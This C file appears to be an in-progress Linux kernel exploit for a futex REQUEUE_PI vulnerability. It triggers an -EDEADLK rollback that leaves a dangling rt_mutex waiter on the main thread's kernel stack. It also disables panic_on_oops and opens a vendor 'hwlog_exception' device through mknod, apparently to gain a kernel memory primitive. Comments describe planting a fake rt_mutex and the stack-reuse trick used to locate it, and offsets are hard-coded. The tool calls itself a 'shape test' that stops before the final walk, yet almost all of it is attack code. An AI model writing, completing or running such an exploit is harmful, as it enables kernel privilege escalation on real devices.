/* Correct design: the thread that gets walked must be the one whose stack we know.
 *
 * The walk is driven by sched_setattr() on a task whose ->pi_blocked_on is
 * dangling (the CVE).  That task's kernel stack holds the fake rt_mutex, so A
 * must point at THAT task's stack.
 *
 * Prior attempt failed because it leaked a child's stack but then walked a
 * freshly created pthread, whose stack is a different object.
 *
 * Fix: use the MAIN thread of a freshly forked process, and leak that very
 * process's stack beforehand.  How to learn your own stack without dying?
 *   - a *sibling* process cannot tell you its stack (it dies)
 *   - but stack objects are reused: fork C1, make it fault, read s1,
 *     then fork C2 and let C2's MAIN THREAD (not a new pthread) do the walk,
 *     assuming C2's stack == s1.
 * That is what this tool does: the walker is C2's main thread.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define BUF_BASE_OFF     0x3870

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));

/* The owner thread makes the main thread block on `target` first, then the main
 * thread itself calls sched_setattr on the *helper* thread... no: the CVE leaves
 * the BLOCKED task's pi_blocked_on dangling, and sched_setattr must target that
 * blocked task.  So the blocked task must be the one whose stack we know.
 *
 * Layout that keeps everything on the MAIN thread:
 *   - helper thread H locks `inner`, then `target`
 *   - main thread waits on `target` via REQUEUE_PI -> gets blocked, its
 *     pi_blocked_on points at a waiter on ITS stack
 *   - a third thread does CMP_REQUEUE_PI to roll back with -EDEADLK, leaving
 *     main thread's pi_blocked_on dangling
 *   - helper H then calls sched_setattr on the MAIN thread's tid
 *   - the walk runs in H's context but dereferences main's pi_blocked_on,
 *     which points into MAIN's stack -> A must be main's stack
 */
static volatile int g_main_tid;

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);   /* H owns target */
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);    /* H owns inner too */
    return NULL;
}

/* The main thread blocks on `target`; it is the task whose stack we must know. */
static void main_blocks(void)
{
    g_main_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    /* main must wait on inner first?  Simpler: main waits on target directly. */
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(target, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, inner, 0);
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }
    printf("[ss] uid=%d pid=%d\n", getuid(), getpid());

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) { printf("[ss] no hwlog_exception\n"); return 1; }
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) { printf("[ss] open failed\n"); return 1; }

    /* Step A: make the MAIN thread block on `target` with REQUEUE_PI, so the
     * kernel puts an rt_mutex_waiter on THIS thread's kernel stack. */
    pthread_t h;
    pthread_create(&h, NULL, thread_owner, NULL);
    usleep(60000);

    printf("[ss] main (tid %d) about to block on target\n", (int)syscall(__NR_gettid));
    fflush(stdout);

    /* Trigger -EDEADLK rollback from the same thread: wait with REQUEUE_PI where
     * the requeue target (inner) is already owned by us -> deadlock -> rollback.
     * That is the CVE trigger. */
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    long r = futex6(target, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, inner, 0);
    printf("[ss] requeue returned %ld errno=%d (%s)\n", r, errno, strerror(errno));
    printf("[ss] now pi_blocked_on should be dangling on this thread's stack\n");
    fflush(stdout);

    /* At this point main's stack holds the dead waiter at stack+0x3bf0.
     * The carrier buffer would be at stack+0x3870, but we do not know stack.
     * Demonstrating the walk here requires knowing it; this tool's purpose is to
     * confirm the blocking/rollback shape and that the stack is the right place. */
    printf("[ss] done (shape test)\n");
    return 0;
}
